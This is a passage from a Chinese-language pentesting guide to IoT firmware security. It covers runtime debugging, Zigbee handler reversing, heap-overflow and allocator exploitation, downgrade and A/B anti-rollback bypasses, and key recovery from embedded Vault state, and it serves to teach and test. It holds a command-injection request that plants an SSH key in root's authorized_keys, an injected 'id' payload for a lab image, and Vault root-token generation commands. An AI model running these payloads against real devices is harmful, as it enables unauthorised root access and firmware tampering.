为便于反复隔离故障，请向稳定的可写卷写入带时间戳的标记文件，并在离线状态下检查；`/dev/kmsg`、FIFO 和临时控制台可能会因速率限制或进程过早退出而产生假阴性。此外，在修改无关代码之前，应先比较各层的准确接口：`uname -r`与`/lib/modules/`、磁盘上的 ext4 特性与内核配置，以及 Mesa `libGL`的版本与 DRI 驱动 ABI 和根据 PCI 信息推导出的驱动名称。某个组件即便存在，甚至能够成功`dlopen()`，仍可能无法使用，因为使用它的组件预期的是另一种 ABI。<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>动态分析实践

在此阶段，使用真实或仿真的设备环境进行分析。必须确保能够通过 shell 访问操作系统和文件系统。模拟可能无法完美复现硬件交互，因此有时需要重启模拟环境。分析时应重新检查文件系统，利用暴露的网页和网络服务，并探查引导加载程序漏洞。固件完整性测试对于识别潜在的后门漏洞至关重要。

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>运行时分析技术

运行时分析是指在进程或二进制文件所处的运行环境中与其交互，并使用 gdb-multiarch、Frida 和 Ghidra 等工具设置断点、通过模糊测试及其他技术发现漏洞。

对于没有完整调试器的嵌入式目标设备，可将静态链接的 **`gdbserver`** 复制到设备上，然后远程连接：<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Zigbee／无线电协处理器消息映射

在物联网集线器中，RF 协议栈通常由**无线电 MCU**和 Linux 用户空间进程共同承担。一个实用的工作流程是映射以下路径：<sup>[[8]](#references)</sup>

1. 空中的**RF 帧**
2. 无线电 MCU 上的**控制器端解析器**
3. 转发到 Linux 的**串行/UART 文本或 TLV 协议**（例如 `/dev/tty*`）
4. 主守护进程中的**应用程序分发器**
5. **特定协议的处理程序／状态机**

这种架构产生了两个逆向分析目标，而非一个。如果控制器会将二进制无线电帧转换为文本协议（例如 `Group,Command,arg1,arg2,...`），则应还原以下内容：

- **消息组**和分发表
- 哪些消息可来自**网络**，哪些只能来自控制器本身
- 确切的**制造商专属判别字段**（例如 Zigbee 的 `manufacturer_code` 和自定义的 `cluster_command`）
- 哪些处理程序只有在**配网**、发现或固件／型号下载阶段才能访问

对于 Zigbee，应捕获配对流量，并检查目标设备是否仍依赖默认的**链路密钥** `ZigBeeAlliance09`。如果是，嗅探配网流量可能会暴露**网络密钥**。Zigbee 3.0 安装码可降低此风险，因此应记录受测设备是否确实强制要求使用安装码。

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>制造商专属协议处理程序及受 FSM 控制的可达性

与标准化集群相比，厂商专属的 Zigbee/ZCL 命令往往是更好的目标，因为它们会进入**自定义解析代码**和内部**FSM**，而这些代码和状态机经过严格验证的程度通常较低。<sup>[[8]](#references)</sup>

实用工作流程：

- 逆向分析命令分发器，直到找到**仅供厂商使用的处理程序**。
- 还原**FSM 状态**、**事件**、**检查**、**动作**和**下一状态**表。
- 识别会自动推进的**过渡状态**，以及最终会重置或释放攻击者可控状态的重试/错误分支。
- 确认哪些合法协议交互是使守护进程进入易受攻击状态所必需的，而不是假定有漏洞的处理程序始终可达。

对于对时序敏感的协议，使用 Python 框架重放数据包可能太慢。更可靠的做法是在真实硬件（例如 **nRF52840**）上模拟合法设备，并使用厂商级协议栈，以便呈现正确的**端点**、**属性**和配网时序。

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>嵌入式守护进程中的分片下载漏洞类型

嵌入式守护进程中反复出现的一类固件漏洞涉及**分片 blob/模型/配置下载**：<sup>[[8]](#references)</sup>

1. **第一个分片**（`offset == 0`）会存储 `ctx->total_size` 并分配 `malloc(total_size)`。
2. 后续分片只会验证攻击者可控的**数据包本地**字段，例如 `packet_total_size >= offset + chunk_len`。
3. 复制操作使用 `memcpy(&ctx->buffer[offset], chunk, chunk_len)`，却没有检查其是否超出**最初分配的大小**。

这使攻击者能够发送：

- 一个有效的首个分片，其中声明的总大小**较小**，从而强制进行小型堆分配。
- 一个后续分片，其**预期偏移量**正确，但 `chunk_len` 更大。
- 一个伪造的数据包本地大小，使其通过新一轮检查，同时仍然溢出最初分配的缓冲区。

如果有漏洞的路径位于配网逻辑之后，利用时必须包含足够的**设备模拟**，先使目标进入预期的模型下载或 blob 下载状态，再发送格式错误的分片。

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>由协议驱动的 `free()` 触发

在嵌入式守护进程中，触发堆元数据利用最简单的方式通常不是“等待清理”，而是**强制触发协议自身的错误处理**：<sup>[[8]](#references)</sup>

- 发送格式错误的后续分片，使 FSM 进入**重试**或**错误**状态。
- 超过重试阈值，使守护进程**重置上下文**并释放已损坏的缓冲区。
- 利用这一可预测的 `free()`，在进程因其他原因崩溃之前触发分配器侧的原语。

这对嵌入式 Linux 中的 **musl/uClibc/dlmalloc 类**分配器尤其有用，因为破坏 chunk 元数据可以将 unlink/unbin 逻辑转化为写入原语。一种稳定的做法是破坏**大小字段**，将分配器遍历重定向到**溢出缓冲区中布置的伪造 chunk**，而不是立即覆盖真实 bin 指针并导致进程崩溃。

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>二进制利用与概念验证

为已识别的漏洞开发 PoC，需要深入了解目标架构，并使用较低级语言编程。嵌入式系统中的二进制运行时保护并不常见，但如果存在，可能就需要使用返回导向编程（ROP）等技术。

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>uClibc fastbin 利用说明（嵌入式 Linux）

- **Fastbin 与合并：** uClibc 使用类似 glibc 的 fastbin。后续的大型分配可能触发 `__malloc_consolidate()`，因此任何伪造的 chunk 都必须通过检查（大小合理、`fd = 0`，且相邻 chunk 被视为“正在使用”）。<sup>[[6]](#references)</sup>
- **ASLR 下的非 PIE 二进制文件：** 如果启用了 ASLR，但主二进制文件是**非 PIE**，则二进制文件内部的 `.data/.bss` 地址是稳定的。你可以瞄准一个看起来已是有效堆块头部的区域，使 fastbin 分配落在**函数指针表**上。
- **使解析器停止的 NUL：** 解析 JSON 时，负载中的 `\x00` 可以停止解析，同时保留后续由攻击者控制的字节，用于栈迁移/ROP 链。
- **通过 `/proc/self/mem` 执行 Shellcode：** ROP 链可以调用 `open("/proc/self/mem")`、`lseek()` 和 `write()`，在已知映射中写入可执行的 Shellcode 并跳转到该处。

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>用于固件分析的预配置操作系统

[AttifyOS](https://github.com/adi0x90/attifyos) 和 [EmbedOS](https://github.com/scriptingxss/EmbedOS) 等操作系统提供预配置环境，配备必要工具，可用于固件安全测试。

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>用于分析固件的预配置操作系统

- [**AttifyOS**](https://github.com/adi0x90/attifyos)：AttifyOS 是一个发行版，旨在帮助你对物联网 (IoT) 设备进行安全评估和渗透测试。它提供预配置环境并预装所有必要工具，为你节省大量时间。
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS)：基于 Ubuntu 18.04 的嵌入式安全测试操作系统，预装了固件安全测试工具。

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>固件降级攻击与不安全的更新机制

即使供应商为固件映像实现了加密签名检查，**也常常会遗漏版本回滚（降级）保护**。如果引导加载程序或恢复加载程序仅使用嵌入的公钥验证签名，却不比较待刷写映像的*版本*（或单调计数器）， 攻击者就能合法安装**仍带有有效签名的较旧易受攻击固件**，从而重新引入已修补的漏洞。<sup>[[4]](#references)</sup>

典型攻击流程：

1. **获取较旧的签名映像**
   * 从供应商的公开下载门户、CDN 或支持网站获取。
   * 从配套的移动端/桌面端应用中提取（例如，从 Android APK 的 `assets/firmware/` 目录中提取）。
   * 从 VirusTotal、互联网档案、论坛等第三方存储库中获取。
2. 通过任何开放的更新渠道**将映像上传或提供给设备**：
   * Web 界面、移动应用 API、USB、TFTP、MQTT 等。
   * 许多面向消费者的 IoT 设备开放了*未经身份验证*的 HTTP(S) 端点，这些端点会接受 Base64 编码的固件数据块，在服务器端解码并触发恢复/升级流程。
3. 降级后，利用一个在较新版本中已修补的漏洞（例如后来添加的命令注入过滤器）。
4. 获得持久控制后，可以选择刷回最新映像或禁用更新，以避免被发现。

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>示例：降级后的命令注入

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

在存在漏洞的（降级后）固件中，`md5` 参数会未经清理就直接拼接到 Shell 命令中，从而允许注入任意命令（此处用于启用基于 SSH 密钥的 root 访问权限）。后续固件版本引入了基本的字符过滤器，但由于缺少降级保护，这项修复形同虚设。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>从移动应用中提取固件

许多厂商会将完整的固件映像打包在配套移动应用中，以便应用通过蓝牙/Wi-Fi 更新设备。这些软件包通常以未加密形式存储在 APK/APEX 中，路径类似于 `assets/fw/` 或 `res/raw/`。使用 `apktool`、`ghidra` 等工具，甚至简单的 `unzip`，都可以提取已签名映像，无需接触实体硬件。<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>A/B 分区槽设计中仅限更新程序的防回滚绕过

一些厂商确实实现了防降级**棘轮机制**，但只在*更新程序*逻辑中实现（例如通过 CAN 执行的 UDS 例程、恢复命令或用户空间 OTA 代理）。如果**引导加载程序**之后只检查映像签名/CRC，并信任分区表或分区槽元数据，回滚保护仍可能被绕过。<sup>[[7]](#references)</sup>

典型的脆弱设计：

- 固件元数据包含版本描述符以及**安全棘轮** /单调计数器。
- 更新程序将映像棘轮值与持久存储中的值进行比较，并拒绝较旧的已签名映像。
- 引导加载程序**不会**解析该棘轮值，只会在启动所选分区槽之前验证标头、CRC 和签名。
- 分区槽激活状态单独存储在分区表或每个分区槽的代数计数器中，且与经过验证的固件摘要**没有经过加密绑定**。

这会在双分区槽系统中形成一种**验证一个映像/启动另一个映像**的原语。如果攻击者能让更新程序使用当前的已签名映像将分区槽 B 标记为下次启动目标，并能在重启前再覆盖分区槽 B，引导加载程序仍可能启动降级后的映像，因为它只信任已提交的分区槽元数据。

常见的滥用模式：

1. 将**当前版本的已签名**固件上传到备用分区槽，并运行常规验证/切换流程，使布局将该分区槽标记为下一个活动分区槽。
2. **暂时不要重启**。在同一会话中再次进入分区槽准备/擦除流程。
3. 利用过期的启动状态或分区槽选择逻辑，使更新程序擦除刚刚提升为活动状态的**同一个物理分区槽**。
4. 将**较旧但仍经过签名**的固件写入该分区槽。
5. 跳过用于强制执行棘轮机制的验证流程，直接重启。
6. 引导加载程序选择已提升的分区槽，只验证签名/完整性，然后启动旧映像。

逆向分析 A/B 更新实现时的检查要点：

- 分区槽选择取决于**启动时标志**，而这些标志在成功切换后不会刷新。
- 一种类似 `prepare_passive_slot()` 的例程，会根据过时状态擦除插槽，而非依据**当前已提交的布局**。
- 一种类似 `part_write_layout()` 的函数，只会递增**代数计数器**／激活标志，而不会存储经过验证的映像哈希值。
- 防回滚检查仅在用户空间或更新程序代码中实现，**而未**在 ROM／引导加载程序／安全启动阶段实现。
- 擦除或恢复例程在插槽内容被移除并重写后，仍将其标记为可启动。

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>评估更新逻辑的检查清单

* *更新端点*的传输／身份验证是否得到了充分保护（TLS + 身份验证）？
* 设备在刷写前是否会比较**版本号**或**单调递增的防回滚计数器**？
* 映像是否在安全启动链中得到验证（例如由 ROM 代码检查签名）？
* **引导加载程序是否强制执行与更新程序相同的防回滚机制**，而非仅检查签名／CRC？
* 插槽激活元数据是否**与经过验证的固件摘要／版本绑定**，还是插槽在升级后仍可被修改？
* 插槽切换成功后，设备是否会被强制重启？还是后续更新／擦除例程在同一会话中仍可访问？
* 用户空间代码是否会执行额外的合理性检查（例如允许的分区映射、型号）？
* *部分*或*备份*更新流程是否复用相同的验证逻辑？

> 💡  如果上述任一项缺失，该平台很可能容易受到回滚攻击。

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>用于练习的易受攻击固件

要练习发现固件中的漏洞，可以从以下易受攻击的固件项目入手。

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- Damn Vulnerable Router Firmware Project（极易受攻击的路由器固件项目）
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Damn Vulnerable ARM Router（DVAR，极易受攻击的 ARM 路由器）
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Azeria 实验室虚拟机 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Damn Vulnerable IoT Device（DVID，极易受攻击的物联网设备）
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>对比存在漏洞的 IoT 镜像与其修复版孪生镜像

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench) 提供合成的 Yocto `qemuarm64` 镜像，每个镜像包含一种设备配置和一个弱点，并提供修复版孪生镜像以供比较。<sup>[[16]](#references)</sup>这些是实验室镜像， **并非厂商固件**：一些源自无线通信的案例通过 MQTT 或 TCP 传输应用帧，而不是模拟无线通信。<sup>[[17]](#references)</sup>仅在隔离、可随时销毁的环境中运行；不要将转发端口暴露给不受信任的网络。<sup>[[16]](#references)</sup>

要对漏洞利用进行回归测试，请构建一个镜像及其`-fixed`版本，并**每次启动一个**， 然后向每个镜像发送相同的输入。<sup>[[17]](#references)[[18]](#references)</sup>修复版保留设备和服务，但移除了目标弱点。<sup>[[18]](#references)</sup>`--only-fixed`仅选择已修正的镜像， 而`--firmware`将构建范围限制为指定 ID。<sup>[[19]](#references)</sup>Docker Compose 构建 Yocto 镜像；在主机上启动需要 QEMU 和`zstd`，或者在 Linux Docker 主机上使用`scripts/run-qemu-docker.sh`。<sup>[[16]](#references)</sup>

例如，在基准测试仓库根目录下，对比智能插座 MQTT 维护场景中的[命令注入](../../pentesting-web/command-injection.md)案例。<sup>[[17]](#references)</sup>在一个终端中启动易受攻击的镜像， 然后在另一个终端中运行客户端；启动修复版镜像前先停止 QEMU，并重复发送相同的客户端请求。<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>客户端使用主机转发的 MQTT 端口`1883`；易受攻击版本的响应包含`uid=0(root)`，而修复版镜像不应执行注入的`id`。<sup>[[17]](#references)[[18]](#references)</sup>这验证的是漏洞利用的实际效果，而不只是静态检测结果。

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

若要了解其他镜像 ID 和特定协议的测试客户端，请参阅基准测试的设备负载指南。其合成 PLC 案例将来宾机的 Modbus/TCP`502`端口转发到主机的`1502`端口；[Modbus](../../network-services-pentesting/pentesting-modbus.md)和[MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md)页面介绍了相关协议。<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>从嵌入式 KMS／Vault 状态中恢复固件解密密钥

当更新映像将少量明文元数据与大型高熵数据块混合在一起时，不要急着暴力破解，先对容器进行初步分析：<sup>[[1]](#references)</sup>

- 使用 `hexdump`、`xxd`、`strings -tx`、`base64 -d` 和 `binwalk -E` 转储文件头、偏移量和行边界。
- `Salted__` 通常表示 OpenSSL `enc` 格式：接下来的 8 个字节是盐值，其余字节是密文。
- 如果某个 Base64 字段解码后恰好是 `256` 字节，那就很可能是 RSA-2048 密文，其中封装了随机固件密码/会话密钥。
- 同一文件中的分离式 PGP 数据通常只用于保护真实性；不要认为它就是保密机制。

如果静态密钥搜寻（`grep`、`strings`、PEM/PGP 搜索）没有结果，就逆向分析**实际解密流程**，而不只是搜索私钥：

- 反编译更新程序/管理二进制文件，追踪谁读取加密数据块、哪个辅助程序/API 对其解封装，以及它请求的逻辑密钥名称。
- 在提取出的根文件系统中搜索 KMS 状态（`vault/`、`transit/`、`pkcs11`、`keystore`、`sealed-secrets`），以及单元文件和初始化脚本。
- 将明文 `vault operator unseal ...`、恢复密钥、引导令牌或本地 KMS 自动解封脚本视同私钥材料。

如果设备随附原始 Vault 二进制文件和存储后端，重放该环境通常比重新实现 Vault 内部机制更容易：

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

在克隆的 KMS 上取得 root 权限后：

- 仅在隔离的克隆环境中将 transit 密钥设为可导出：`vault write transit/keys/<name>/config exportable=true`
- 导出解封装密钥：`vault read transit/export/encryption-key/<name>`
- 使用 KMS 所用的确切填充/哈希组合尝试恢复的 RSA 密钥。PKCS#1 v1.5 解密失败，默认 OAEP 解密也失败，**并不能**证明密钥有误；许多基于 Vault 的流程使用 SHA-256 的 OAEP，而常见库默认使用 SHA-1。
- 如果载荷以 `Salted__` 开头，请准确复现厂商的 OpenSSL KDF（`EVP_BytesToKey`，旧款设备上通常使用 MD5），然后再尝试 AES-CBC 解密。

这样一来，“加密固件”就成了一个更一般的问题：**恢复设备端的实际操作密钥，然后离线复现确切的解封装和 KDF 参数**。

## <span class="translation-source-anchor" id="training-and-certifications"></span>培训与认证

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [用 Claude 破解固件：资深级技能，初级级自主性](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [固件安全测试方法](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [实战 IoT 黑客技术：攻击物联网的权威指南](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [在废弃硬件中利用零日漏洞——Trail of Bits 博客](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [一台 20 美元的智能设备如何让我进入你的家](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [现在你看见 mi：现在你被攻陷了](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv——从充电接口入侵特斯拉壁挂式充电器——第二部分：绕过防降级机制](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [让它闪烁：通过无线方式入侵 Philips Hue Bridge](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [在 QEMU 上获取 Tesla OS 的 ROOT 权限（第 1 部分）：解包](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Linux 内核文档 - dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [在 QEMU 上获取 Tesla OS 的 ROOT 权限（第 2 部分）：调试与修复](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Dell BIOS 密码：脆弱的 XOR 加密可从 SPI 闪存中恢复密码（CVE-2026-40639）](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn - Dell BIOS 密码恢复工具](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — 硬件黑客入门复习（第 2 部分）](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [我们为何以及如何破解 Cypherock 硬件钱包：完整经过](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [IoTPwnBench 自述文件](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [IoTPwnBench 原生设备场景和有效载荷](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [IoTPwnBench 修正后的孪生设备及固件构建指南](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [IoTPwnBench 构建选择器脚本](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [破解 My Arcade Contra 便携游戏机——第二部分](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
